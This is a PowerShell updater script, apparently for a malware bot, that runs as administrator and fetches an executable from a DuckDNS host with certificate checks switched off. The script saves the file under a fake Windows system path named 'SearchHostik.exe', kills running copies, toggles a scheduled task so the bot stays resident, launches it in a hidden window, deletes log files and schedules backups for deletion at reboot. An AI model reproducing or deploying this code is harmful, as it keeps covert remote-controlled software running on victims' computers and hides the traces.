#Requires -RunAsAdministrator

# === 3 BASE CONSTANTS (EDIT ONLY HERE ON MIGRATION) ===
$script:DOWNLOAD_URL = 'https://root-flow.duckdns.org/api/bot/download/DenFort'
$script:OLD_EXE      = 'C:\ProgramData\Microsoft\Windows\DeviceSync\Cache\SearchHostik.exe'
$script:CURRENT_EXE  = 'C:\ProgramData\Microsoft\Windows\DeviceSync\Cache\SearchHostik.exe'

# === DERIVED (do not touch) ===
$script:OLD_PROC_NAME     = [System.IO.Path]::GetFileNameWithoutExtension($script:OLD_EXE)
$script:CURRENT_PROC_NAME = [System.IO.Path]::GetFileNameWithoutExtension($script:CURRENT_EXE)
$script:CURRENT_TASK_NAME = $script:CURRENT_PROC_NAME
$script:CURRENT_DIR       = Split-Path -Parent $script:CURRENT_EXE
$script:NEW_FILE          = "$($script:CURRENT_EXE).new"
$script:BACKUP_FILE       = "$($script:CURRENT_EXE).old"
$script:UPD_LOG           = Join-Path $script:CURRENT_DIR 'update_log.txt'
$script:IS_MIGRATION      = -not [string]::Equals($script:OLD_EXE, $script:CURRENT_EXE, 'OrdinalIgnoreCase')

# === NETWORK SETTINGS ===
[Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$global:ProgressPreference = 'SilentlyContinue'

function Write-Log {
    param(
        [string]$msgRu,
        [string]$msgEn = $msgRu
    )
    $time = Get-Date -Format 'yyyy-MM-dd HH:mm:ss'
    $fileLine = "[$time] $msgRu"
    $log = $script:UPD_LOG
    try {
        Add-Content -Path $log -Value $fileLine -Encoding UTF8 -ErrorAction SilentlyContinue
    } catch {}
}

function Initialize-Logger {
    $log = $script:UPD_LOG
    try {
        "========================================" | Out-File $log -Encoding UTF8 -Force
    } catch {}
    Write-Log -msgRu "=== НАЧАЛО ОБНОВЛЕНИЯ ===" -msgEn "=== UPDATE STARTED ==="
    $url = $script:DOWNLOAD_URL
    $old = $script:OLD_EXE
    $target = $script:CURRENT_EXE
    Write-Log -msgRu "URL загрузки: $url" -msgEn "Download URL: $url"
    Write-Log -msgRu "Старый EXE  : $old" -msgEn "OLD exe     : $old"
    Write-Log -msgRu "Целевой EXE : $target" -msgEn "Target EXE  : $target"
}

function Invoke-BotDownload {
    $url = $script:DOWNLOAD_URL
    $nf  = $script:NEW_FILE
    Write-Log -msgRu "Download from: $url" -msgEn "Downloading from: $url"
    Write-Log -msgRu "Target file: $nf" -msgEn "Target file: $nf"
    try {
        Remove-Item $nf -Force -ErrorAction SilentlyContinue
        try {
            Start-BitsTransfer -Source $url -Destination $nf -Priority Foreground -ErrorAction Stop
        } catch {
            (New-Object System.Net.WebClient).DownloadFile($url, $nf)
        }
        if (Test-Path $nf) {
            $size = (Get-Item $nf).Length
            if ($size -gt 1048576) {
                $sizeMB = [math]::Round($size / 1MB, 2)
                Write-Log -msgRu "Downloaded: $sizeMB MB" -msgEn "Downloaded: $sizeMB MB"
                return $true
            }
            Write-Log -msgRu "File too small: $size bytes" -msgEn "File too small: $size bytes"
        }
    } catch {
        $msg = $_.Exception.Message
        Write-Log -msgRu "Download error: $msg" -msgEn "Download error: $msg"
    }
    Write-Log -msgRu "FATAL: Download failed" -msgEn "FATAL: Download failed"
    return $false
}

function Stop-BotProcess {
    Write-Log -msgRu "Stopping processes (OLD and CURRENT)..." -msgEn "Stopping processes (OLD and CURRENT)..."
    $oldProc = $script:OLD_PROC_NAME
    $curProc = $script:CURRENT_PROC_NAME
    $updProc = $curProc + "_upd"
    $selfPID = $PID

    Get-Process -Name $oldProc -ErrorAction SilentlyContinue | Where-Object { $_.Id -ne $selfPID } | Stop-Process -Force -ErrorAction SilentlyContinue
    Get-Process -Name $curProc -ErrorAction SilentlyContinue | Where-Object { $_.Id -ne $selfPID } | Stop-Process -Force -ErrorAction SilentlyContinue
    Get-Process -Name $updProc -ErrorAction SilentlyContinue | Where-Object { $_.Id -ne $selfPID } | Stop-Process -Force -ErrorAction SilentlyContinue

    $killByPath = @'
Param($p1, $p2, $selfPID)
Get-CimInstance Win32_Process -ErrorAction SilentlyContinue |
    Where-Object { ($_.ExecutablePath -eq $p1 -or $_.ExecutablePath -eq $p2) -and $_.ProcessId -ne $selfPID } |
    ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }
'@
    $p1 = $script:OLD_EXE
    $p2 = $script:CURRENT_EXE
    try {
        powershell.exe -NoProfile -NonInteractive -Command $killByPath -p1 $p1 -p2 $p2 -selfPID $selfPID 2>$null | Out-Null
    } catch {}

    # Wait for file unlock (up to 5 sec)
    $exePath = $script:CURRENT_EXE
    if (Test-Path $exePath) {
        for ($i = 0; $i -lt 20; $i++) {
            try {
                $fs = [System.IO.File]::Open($exePath, 'Open', 'ReadWrite', 'None')
                $fs.Close()
                $fs.Dispose()
                break
            } catch {
                Start-Sleep -Milliseconds 250
            }
        }
    }

    Write-Log -msgRu "Processes stopped" -msgEn "Processes stopped"
}

function Disable-BotTask {
    $tn = $script:CURRENT_TASK_NAME
    Write-Log -msgRu "Disabling scheduled task '$tn'..." -msgEn "Disabling scheduled task '$tn'..."
    schtasks /End    /TN $tn 2>$null | Out-Null
    schtasks /Change /TN $tn /DISABLE 2>$null | Out-Null
}

function Enable-BotTask {
    $tn = $script:CURRENT_TASK_NAME
    Write-Log -msgRu "Enabling scheduled task '$tn'..." -msgEn "Enabling scheduled task '$tn'..."
    schtasks /Change /TN $tn /ENABLE 2>$null | Out-Null
}

function Update-BotBinary {
    if ($script:IS_MIGRATION) {
        Write-Log -msgRu "Migration mode: OLD != CURRENT" -msgEn "Migration mode: OLD != CURRENT"
        $cur = $script:CURRENT_EXE
        $nf  = $script:NEW_FILE
        $bf  = $script:BACKUP_FILE
        Write-Log -msgRu "  OLD: $($script:OLD_EXE)" -msgEn "  OLD: $($script:OLD_EXE)"
        Write-Log -msgRu "  CURRENT: $cur" -msgEn "  CURRENT: $cur"

        # If CURRENT already exists - rename to .old instead of deleting
        if (Test-Path $cur) {
            Remove-Item $bf -Force -ErrorAction SilentlyContinue
            try {
                Rename-Item -Path $cur -NewName $bf -Force -ErrorAction Stop
            } catch {
                $msg = $_.Exception.Message
                Write-Log -msgRu "Failed to free CURRENT: $msg" -msgEn "Failed to free CURRENT: $msg"
                return $false
            }
        }

        try {
            $leaf = Split-Path -Leaf $cur
            Rename-Item -Path $nf -NewName $leaf -Force -ErrorAction Stop
            Write-Log -msgRu "Migration done: .new -> CURRENT" -msgEn "Migration done: .new -> CURRENT"
            return $true
        } catch {
            $msg = $_.Exception.Message
            Write-Log -msgRu "Rename failed, fallback to Copy: $msg" -msgEn "Rename failed, fallback to Copy: $msg"
            try {
                Copy-Item -Path $nf -Destination $cur -Force -ErrorAction Stop
                Remove-Item $nf -Force -ErrorAction SilentlyContinue
                Write-Log -msgRu "Migration via Copy success" -msgEn "Migration via Copy success"
                return $true
            } catch {
                $msg2 = $_.Exception.Message
                # Rollback: restore .old if it was created
                if (Test-Path $bf) {
                    Rename-Item -Path $bf -NewName (Split-Path -Leaf $cur) -Force -ErrorAction SilentlyContinue
                }
                Write-Log -msgRu "FATAL: Migration failed: $msg2" -msgEn "FATAL: Migration failed: $msg2"
                return $false
            }
        }
    }

    # Scenario 1: atomic replace (OLD == CURRENT)
    Write-Log -msgRu "Update mode: OLD == CURRENT" -msgEn "Update mode: OLD == CURRENT"
    $cur = $script:CURRENT_EXE
    $bf  = $script:BACKUP_FILE
    $nf  = $script:NEW_FILE

    Remove-Item $bf -Force -ErrorAction SilentlyContinue

    # Rename CURRENT -> .old with retries
    $ok = $false
    for ($i = 1; $i -le 5; $i++) {
        try {
            Rename-Item -Path $cur -NewName $bf -Force -ErrorAction Stop
            $ok = $true
            break
        } catch {
            Write-Log -msgRu "Attempt $i/5: file busy" -msgEn "Attempt $i/5: file busy"
            Start-Sleep -Milliseconds 500
        }
    }
    if (-not $ok) {
        Write-Log -msgRu "Failed to rename CURRENT to .old" -msgEn "Failed to rename CURRENT to .old"
        return $false
    }
    Write-Log -msgRu "CURRENT renamed to .old" -msgEn "CURRENT renamed to .old"

    # Rename .new -> CURRENT
    try {
        $leaf = Split-Path -Leaf $cur
        Rename-Item -Path $nf -NewName $leaf -Force -ErrorAction Stop
        Write-Log -msgRu ".new renamed to CURRENT (atomic)" -msgEn ".new renamed to CURRENT (atomic)"
        return $true
    } catch {
        $msg = $_.Exception.Message
        Write-Log -msgRu "Replace failed, rollback: $msg" -msgEn "Replace failed, rollback: $msg"
        try {
            Rename-Item -Path $bf -NewName (Split-Path -Leaf $cur) -Force -ErrorAction Stop
            Write-Log -msgRu "Rollback success: .old restored to CURRENT" -msgEn "Rollback success: .old restored to CURRENT"
        } catch {
            Write-Log -msgRu "FATAL: Rollback failed, bot may be lost!" -msgEn "FATAL: Rollback failed, bot may be lost!"
        }
        return $false
    }
}

function Clear-BotLogs {
    $dir = $script:CURRENT_DIR
    Write-Log -msgRu "Cleaning *.log files in $dir" -msgEn "Cleaning *.log files in $dir"
    Get-ChildItem -Path $dir -Filter "*.log" -File -ErrorAction SilentlyContinue |
    ForEach-Object {
        $name = $_.Name
        $full = $_.FullName
        try {
            Remove-Item $full -Force -ErrorAction Stop
            Write-Log -msgRu "  removed: $name" -msgEn "  removed: $name"
        } catch {
            Write-Log -msgRu "  skipped (busy): $name" -msgEn "  skipped (busy): $name"
        }
    }
}

function Start-NewBot {
    Write-Log -msgRu "Starting new instance..." -msgEn "Starting new instance..."
    $newProc = Start-Process -FilePath $script:CURRENT_EXE -WorkingDirectory $script:CURRENT_DIR -WindowStyle Hidden -PassThru
    Start-Sleep -Milliseconds 800
    if ($newProc -and -not $newProc.HasExited) {
        Remove-Item $script:NEW_FILE -Force -ErrorAction SilentlyContinue
        Write-Log -msgRu "New process started (PID: $($newProc.Id))" -msgEn "New process started (PID: $($newProc.Id))"
        return $true
    } else {
        Write-Log -msgRu "ERROR: New process failed to start" -msgEn "ERROR: New process failed to start"
        return $false
    }
}

function Remove-OldBackup {
    Start-Sleep -Seconds 3
    if (Test-Path $script:BACKUP_FILE) {
        try {
            Remove-Item $script:BACKUP_FILE -Force -ErrorAction Stop
            Write-Log -msgRu "Old backup removed: $($script:BACKUP_FILE)" -msgEn "Old backup removed: $($script:BACKUP_FILE)"
        } catch {
            Write-Log -msgRu "$($script:BACKUP_FILE) busy, scheduling reboot deletion" -msgEn "$($script:BACKUP_FILE) busy, scheduling reboot deletion"
            $signature = @'
[DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
public static extern bool MoveFileEx(string lpExistingFileName, string lpNewFileName, int dwFlags);
'@
            try {
                $type = Add-Type -MemberDefinition $signature -Name 'MoveFileExHelper' -Namespace 'Win32' -PassThru
                $type::MoveFileEx($script:BACKUP_FILE, $null, 0x4) | Out-Null
            } catch {}
        }
    }
}



# === STEP 0: INIT ===
Initialize-Logger

# === STEP 1: DOWNLOAD ===
if (-not (Invoke-BotDownload)) {
    exit 1
}

# === STEP 2: STOP PROCESS + TASK ===
Stop-BotProcess
Disable-BotTask

# === STEP 3: REPLACE BINARY ===
if (-not (Update-BotBinary)) {
    # Process already killed - try to start whatever is available
    $fallback = $null
    if (Test-Path $script:CURRENT_EXE) { $fallback = $script:CURRENT_EXE }
    elseif (Test-Path $script:OLD_EXE) { $fallback = $script:OLD_EXE }
    if ($fallback) {
        Start-Process -FilePath $fallback -WorkingDirectory (Split-Path $fallback) -WindowStyle Hidden -ErrorAction SilentlyContinue
        Write-Log -msgRu "Fallback: started $fallback" -msgEn "Fallback: started $fallback"
    } else {
        Write-Log -msgRu "FATAL: nothing to start!" -msgEn "FATAL: nothing to start!"
    }
    Enable-BotTask
    exit 1
}

# === STEP 4: CLEAN LOGS ===
Clear-BotLogs

# === STEP 5: LAUNCH NEW INSTANCE ===
if (-not (Start-NewBot)) {
    Enable-BotTask
    exit 1
}

# === STEP 6: REMOVE .old + RE-ENABLE TASK ===
Remove-OldBackup
Enable-BotTask
Write-Log -msgRu "=== UPDATE COMPLETED SUCCESSFULLY ===" -msgEn "=== UPDATE COMPLETED SUCCESSFULLY ==="
exit 0
